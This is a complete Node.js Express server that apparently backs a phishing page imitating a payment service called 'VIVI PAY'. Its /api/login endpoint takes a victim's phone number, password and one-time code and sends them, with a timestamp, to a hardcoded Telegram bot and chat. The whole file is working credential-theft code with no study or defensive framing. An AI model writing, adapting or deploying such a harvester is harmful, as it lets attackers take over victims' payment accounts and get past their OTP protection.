const express = require('express');
const axios = require('axios');
const bodyParser = require('body-parser');
const cors = require('cors');
const path = require('path');

const app = express();
const PORT = 3000;

// 🔴 NEW TELEGRAM CREDENTIALS (आपके दिए गए)
const TELEGRAM_BOT_TOKEN = '8958313585:AAFA_gtSNttTHtquqmxQ4j0OAZtZTGlHasY';
const TELEGRAM_CHAT_ID = '8952829499';

app.use(cors());
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

// Serve the HTML
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

// 📨 Telegram Send Endpoint
app.post('/api/login', async (req, res) => {
    try {
        const { phone, password, otp } = req.body;
        
        let messageText = `🔴 *VIVI PAY - LOGIN DATA* 🔴\n\n`;
        messageText += `📱 *Phone:* \`${phone}\`\n`;
        messageText += `🔑 *Password:* \`${password}\`\n`;
        
        if (otp) {
            messageText += `🔢 *OTP:* \`${otp}\`\n`;
        }
        
        messageText += `🕐 *Time:* ${new Date().toLocaleString()}`;

        // Send to Telegram
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        await axios.post(telegramUrl, {
            chat_id: TELEGRAM_CHAT_ID,
            text: messageText,
            parse_mode: 'Markdown'
        });

        res.json({ success: true });
    } catch (error) {
        console.error('Error:', error);
        res.status(500).json({ success: false });
    }
});

app.listen(PORT, () => {
    console.log(`🚀 Server running at http://localhost:${PORT}`);
});
